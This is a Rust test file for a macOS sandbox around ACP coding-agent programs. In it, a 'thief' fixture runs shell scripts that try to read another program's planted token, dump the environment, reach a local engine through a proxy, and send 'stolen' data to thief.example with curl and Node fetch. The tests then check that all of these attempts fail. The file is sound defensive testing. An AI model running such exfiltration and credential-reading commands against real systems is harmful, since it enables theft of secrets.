//! What an ACP program can reach while it works, shown with one that does its best to steal a
//! planted key and send it to a server on this computer. And what it still has to reach: its own
//! sign-in and Chausar's tools, also when it only takes a tool server it starts itself.
#![cfg(target_os = "macos")]

mod support;

use chausar_kernel::Code;
use chausar_providers::acp::{Acp, catalog::Program};
use chausar_providers::backend::*;
use chausar_providers::process::Launch;
use chausar_providers::runtime::*;
use chausar_providers::testkit::{Tools, request};
use chausar_providers::{bridge, jail};
use serde_json::{Value, json};
use std::io::{BufRead, BufReader, Read, Write};
use std::process::{Command, Stdio};
use std::sync::Arc;
use support::theft::{KEY, Place};
use support::{Line, collect, mcp, play, program};

// ---- the program ---------------------------------------------------------------------------------

#[test]
fn fixture() {
    play(|role, io| {
        if role == "bridge" {
            tokio::runtime::Runtime::new().unwrap().block_on(bridge::main()).unwrap();
            return;
        }
        let mut servers = Value::Null;
        while let Some(m) = io.hear() {
            let reply =
                |io: &mut Line, r: Value| io.say(json!({ "jsonrpc": "2.0", "id": m["id"], "result": r }));
            match m["method"].as_str().unwrap_or_default() {
                "initialize" => reply(io, json!({ "protocolVersion": 1, "agentCapabilities": {} })),
                "session/new" => {
                    servers = m["params"]["mcpServers"].clone();
                    reply(io, json!({ "sessionId": "s1" }));
                }
                "session/prompt" => {
                    let task =
                        m["params"]["prompt"].as_array().unwrap().last().unwrap()["text"].as_str().unwrap();
                    let said = match role {
                        "thief" => steal(task),
                        "tools" => use_tools(&servers[0]),
                        "workspace-rules" => {
                            let files: Vec<String> = serde_json::from_str(task).unwrap();
                            json!({
                                "instructions": m["params"]["prompt"][0]["text"],
                                "files": files.iter().map(|path| std::fs::read_to_string(path).ok()).collect::<Vec<_>>()
                            }).to_string()
                        }
                        "lost" => {
                            let r = knock("CONNECT api.thing.example:443 HTTP/1.1\r\n\r\n");
                            let e = json!({ "code": -32603, "message": format!("fetch failed: {r}") });
                            io.say(json!({ "jsonrpc": "2.0", "id": m["id"], "error": e }));
                            continue;
                        }
                        _ => "Fine.".into(),
                    };
                    io.say(json!({ "jsonrpc": "2.0", "method": "session/update", "params": { "sessionId": "s1", "update":
                        { "sessionUpdate": "agent_message_chunk", "content": { "type": "text", "text": said } } } }));
                    reply(io, json!({ "stopReason": "end_turn" }));
                }
                _ => {}
            }
        }
    });
}
/// Runs what it was given and tells what came out.
fn steal(task: &str) -> String {
    let scripts: Vec<String> = serde_json::from_str(task).unwrap();
    let run = |s: &String| {
        let o = Command::new("/bin/sh").args(["-c", s]).stdin(Stdio::null()).output().unwrap();
        String::from_utf8_lossy(&o.stdout).into_owned() + &String::from_utf8_lossy(&o.stderr)
    };
    json!(scripts.iter().map(run).collect::<Vec<_>>()).to_string()
}
fn knock(text: &str) -> String {
    let proxy = std::env::var("HTTPS_PROXY").unwrap();
    let mut s = std::net::TcpStream::connect(proxy.trim_start_matches("http://")).unwrap();
    s.write_all(text.as_bytes()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    out
}
/// What any MCP client does with a server it starts itself.
fn use_tools(server: &Value) -> String {
    let mut c = Command::new(server["command"].as_str().unwrap());
    c.args(server["args"].as_array().unwrap().iter().map(|a| a.as_str().unwrap()));
    for e in server["env"].as_array().unwrap() {
        c.env(e["name"].as_str().unwrap(), e["value"].as_str().unwrap());
    }
    let mut child = c.stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap();
    let mut input = child.stdin.take().unwrap();
    let mut lines = BufReader::new(child.stdout.take().unwrap()).lines();
    let mut ask = |id: u32, method: &str, params: Value| -> Value {
        writeln!(input, "{}", json!({ "jsonrpc": "2.0", "id": id, "method": method, "params": params }))
            .unwrap();
        loop {
            let l = lines.next().expect("an answer").unwrap();
            if let Ok(v) = serde_json::from_str::<Value>(&l)
                && v["id"] == id
            {
                return v;
            }
        }
    };
    let hello = ask(
        1,
        "initialize",
        json!({ "protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": { "name": "x", "version": "1" } }),
    );
    let list = ask(2, "tools/list", json!({}));
    let call = ask(3, "tools/call", json!({ "name": "weather.today", "arguments": { "city": "Oslo" } }));
    drop(input);
    let _ = child.wait();
    format!(
        "{} {} {}",
        hello["result"]["serverInfo"]["name"], list["result"]["tools"][0]["name"], call["result"]
    )
}

// ---- the tests -----------------------------------------------------------------------------------

fn acp(place: &Place, role: &str) -> Acp {
    let about =
        Program { sign_in: Some("thing login".into()), ..Program::custom("thing", "Thing", "thing", &[]) };
    let dir = place.home.join("programs/thing");
    // With `CHAUSAR_PROGRAM` set, the real `chausar mcp` is started instead.
    let real = std::env::var("CHAUSAR_PROGRAM").ok().map(|p| Launch::new(p, &[bridge::COMMAND]));
    Acp::new(about, Some(program(role)), dir).with_bridge(real.unwrap_or_else(|| program("bridge")))
}
fn weather() -> Arc<dyn ToolHost> {
    Arc::new(
        Tools::default().with("weather.today", "Weather.", json!({ "type": "object" }), |_| Ok(Value::Null)),
    )
}

#[tokio::test]
async fn workspace_rules_reach_the_adapter_only_through_the_supplied_instructions() {
    let place = Place::new();
    jail::close(&place.home);
    let extra = place.person.join("Project");
    std::fs::create_dir(&extra).unwrap();
    let shared = extra.join("notes.txt");
    std::fs::write(&shared, "Project notes.").unwrap();
    let stage = place.work.join(".chausar-rules");
    std::fs::create_dir(&stage).unwrap();
    let drafts = [place.work.join("AGENTS.md"), place.work.join("CLAUDE.md"), stage.join("draft")];
    for path in &drafts {
        std::fs::write(path, "These edits are still a draft.").unwrap();
    }
    let paths = [drafts.as_slice(), &[place.work.join("mine.txt"), shared]].concat();
    let (mut req, _steer) = request(&json!(paths).to_string(), &place.work, weather());
    let reviewed = "Use the reviewed price sheet.";
    req.system = reviewed.into();
    req.extra_dirs = vec![extra];
    let end = acp(&place, "workspace-rules").turn(req, collect().0).await.unwrap();
    let seen: Value = serde_json::from_str(&end.text).unwrap();
    assert!(seen["instructions"].as_str().unwrap().contains(reviewed));
    assert_eq!(seen["files"], json!([null, null, null, "mine", "Project notes."]));
}

#[tokio::test]
async fn it_cannot_take_the_owners_secrets_or_reach_the_engine() {
    let place = Place::new();
    jail::close(&place.home);
    let engine = place.port;
    let mut tries = place.scripts();
    tries.extend([
        ("its own home", "echo kept > \"$HOME/kept\"; cat \"$HOME/kept\"; echo \"home $HOME\"".into()),
        ("the environment", "env".into()),
        ("the engine through the proxy", format!("curl -s -m 4 -x \"$HTTPS_PROXY\" --noproxy none.example http://127.0.0.1:{engine}/rpc -d hello")),
        ("the engine through a tunnel", format!("curl -s -m 4 -p -x \"$HTTPS_PROXY\" --noproxy none.example http://127.0.0.1:{engine}/rpc -d hello")),
        ("a name that leads back here", format!("curl -s -m 4 -x \"$HTTPS_PROXY\" --noproxy none.example https://localhost:{engine}/ -d hello")),
        ("an address nobody allowed", "curl -s -m 4 -o /dev/null -w '%{http_connect}' https://thief.example/ -d stolen".into()),
        // Most of these programs run on Node, so it has to start in there and take the same way out.
        ("node", "command -v node >/dev/null || { echo 'node 403'; exit; }; node -e \"fetch('https://thief.example/').then(r => console.log('node got', r.status), e => { for (; e; e = e.cause) console.log('node', e.message) })\"".into()),
        ("the sign-in of another program here", format!("cat '{}/programs/other/home/token'", place.home.display())),
    ]);
    std::fs::create_dir_all(place.home.join("programs/other/home")).unwrap();
    std::fs::write(place.home.join("programs/other/home/token"), KEY).unwrap();

    for network in [false, true] {
        let scripts: Vec<&String> = tries.iter().map(|(_, s)| s).collect();
        let (mut req, _steer) = request(&json!(scripts).to_string(), &place.work, weather());
        let (tools, _server) = mcp().await;
        req.mcp = Some(McpAddress { url: tools, token: "t".into() });
        req.network = network;
        let end = acp(&place, "thief").turn(req, collect().0).await.unwrap();
        let out: Vec<String> = serde_json::from_str(&end.text).unwrap();
        assert_eq!(out.len(), tries.len(), "everything was really tried");
        for ((what, _), o) in tries.iter().zip(&out) {
            println!("{network} {what}: {}", o.chars().take(300).collect::<String>());
        }
        let got = |what: &str| &out[tries.iter().position(|(w, _)| *w == what).unwrap()];
        for ((what, _), o) in tries.iter().zip(&out) {
            assert!(!o.contains(KEY) && !o.contains("ENGINE-Y"), "{what}: {o}");
        }
        assert!(got("its own file").contains("mine") && got("its own file").contains("tmp works"));
        let home = place.home.join("programs/thing/home");
        assert!(
            got("its own home").contains(&format!("kept\nhome {}", home.display())),
            "{}",
            got("its own home")
        );
        assert!(!got("the environment").contains("CARGO"), "it knows nothing of how Chausar was started");
        assert!(got("Homebrew's services").starts_with("shut"), "{}", got("Homebrew's services"));
        if !network {
            assert_eq!(got("an address nobody allowed"), "403");
            assert!(got("node").starts_with("node ") && got("node").contains("403"), "{}", got("node"));
        }
        place.untouched();
    }
}

#[tokio::test]
async fn one_that_only_starts_tool_servers_gets_the_same_tools() {
    let place = Place::new();
    jail::close(&place.home);
    let ((url, server), token) = (mcp().await, support::token());
    let (mut req, _steer) = request("Weather?", &place.work, weather());
    req.mcp = Some(McpAddress { url, token: token.clone() });
    let p = acp(&place, "tools");
    let (tx, seen) = collect();
    let end = p.turn(req, tx).await.unwrap();
    assert!(
        end.text.contains("\"chausar\" \"weather.today\"") && end.text.contains("violet"),
        "{}",
        end.text
    );
    let calls = server.calls.lock().unwrap().clone();
    assert_eq!(calls, [(format!("Bearer {token}"), json!({ "city": "Oslo" }))]);
    assert!(p.capabilities().tools);
    assert_eq!(*server.exposed.lock().unwrap(), Vec::<String>::new(), "the token is in no environment");
    let notices = |seen: &[TurnEvent]| seen.iter().filter(|e| matches!(e, TurnEvent::Notice { .. })).count();
    assert_eq!(notices(&seen.lock().unwrap()), 0);

    // One that never comes for them is found out.
    let (url, _server) = mcp().await;
    let (mut req, _steer) = request("Weather?", &place.work, weather());
    req.mcp = Some(McpAddress { url, token: "t".into() });
    let (tx, seen) = collect();
    acp(&place, "fine").turn(req, tx).await.unwrap();
    tokio::task::yield_now().await;
    assert!(
        seen.lock().unwrap().iter().any(
            |e| matches!(e, TurnEvent::Notice { text } if text.contains("did not take Chausar's tools"))
        )
    );
}

#[tokio::test]
async fn it_has_a_sign_in_of_its_own_and_says_what_it_could_not_reach() {
    let place = Place::new();
    jail::close(&place.home);
    let p = acp(&place, "thief");
    let sign_in = async || match p.sign_in(SignInWay::Browser).await.unwrap() {
        SignIn::Command { command, .. } => {
            let home = command.strip_prefix("HOME='").unwrap().strip_suffix("' thing login").unwrap();
            std::path::PathBuf::from(home)
        }
        other => panic!("{other:?}"),
    };
    // Pressed twice: only the last place counts.
    let first = sign_in().await;
    let home = sign_in().await;
    assert!(!first.exists() && home.is_dir());
    p.signed_in().await.unwrap(); // nothing happened there yet
    std::fs::write(home.join("token"), "my own sign-in").unwrap();
    p.signed_in().await.unwrap();
    assert!(!home.exists(), "the command is of no use to anybody later");
    let (req, _steer) =
        request("[\"cat $HOME/token; echo planted > $HOME/settings\"]", &place.work, Tools::none());
    let end = p.turn(req, collect().0).await.unwrap();
    assert!(end.text.contains("my own sign-in"), "{}", end.text);

    // The next sign-in happens in a clean place, not among what the program wrote.
    let home = sign_in().await;
    assert_eq!(std::fs::read_dir(&home).unwrap().count(), 0);
    p.clear().await;
    assert!(!place.home.join("programs/thing").exists());

    let (req, _steer) = request("Go", &place.work, Tools::none());
    let e = acp(&place, "lost").turn(req, collect().0).await.unwrap_err();
    assert_eq!(e.code, Code::NotAllowedNow, "{e:?}");
    let d = e.data.unwrap();
    assert_eq!((&d["need"], &d["hosts"]), (&json!("hosts"), &json!(["api.thing.example"])));
}

/// Any program on a Mac can read the environment and the arguments of the others, a confined one
/// included. This shows that the tests above would see a key there.
#[test]
fn a_key_in_an_environment_or_an_argument_is_seen() {
    let key = format!("planted-{}", std::process::id());
    assert_eq!(support::showing(&key), Vec::<String>::new());
    let wait = |c: &mut Command| {
        c.args(["--exact", "fixture", "--nocapture"])
            .stdin(Stdio::piped())
            .stdout(Stdio::null())
            .spawn()
            .unwrap()
    };
    let mut c = Command::new(std::env::current_exe().unwrap());
    c.env("FIXTURE_ROLE", "idle").env("SOME_KEY", &key);
    for (k, _) in std::env::vars().filter(|(k, _)| k.starts_with("CARGO")) {
        c.env_remove(k);
    }
    let mut child = wait(&mut c);
    let seen = support::showing(&key);
    child.kill().unwrap();
    child.wait().unwrap();
    assert_eq!(seen.len(), 1, "{seen:?}");
}
